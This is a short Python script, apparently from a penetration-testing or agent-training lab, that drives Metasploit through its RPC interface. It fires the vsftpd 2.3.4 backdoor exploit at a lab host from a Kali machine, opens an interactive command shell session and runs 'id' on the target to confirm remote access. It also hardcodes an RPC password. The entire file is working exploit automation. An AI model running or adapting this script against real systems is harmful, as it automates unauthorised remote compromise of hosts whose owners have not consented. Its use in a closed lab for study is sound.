import sys, time
sys.path.insert(0, "/home/kali/rl-lab-reel")
from pymetasploit3.msfrpc import MsfRpcClient
TARGET="192.168.56.11"; KALI="192.168.56.10"
c = MsfRpcClient("labpass123", port=55553, ssl=True)
before=set(c.sessions.list.keys())
cons=c.consoles.console()
def run(cmd,w=1):
    cons.write(cmd+chr(10)); time.sleep(w); out=""
    for _ in range(30):
        r=cons.read(); out+=r.get("data",""); 
        if not r.get("busy",False): break
        time.sleep(1)
    return out
run("use exploit/unix/ftp/vsftpd_234_backdoor")
run("set RHOSTS "+TARGET)
run("set LHOST "+KALI)
print("=== set PAYLOAD ==="); print(run("set PAYLOAD cmd/unix/interact").strip())
out=run("run -z", w=3)
print("=== run ==="); print(out[-500:])
new=set(c.sessions.list.keys())-before
print("=== sessions ==="); print(new)
if new:
    sid=list(new)[0]; s=c.sessions.session(sid)
    s.write("id"+chr(10)); time.sleep(2)
    print("id:",repr(s.read()))
c.consoles.destroy(cons.cid)
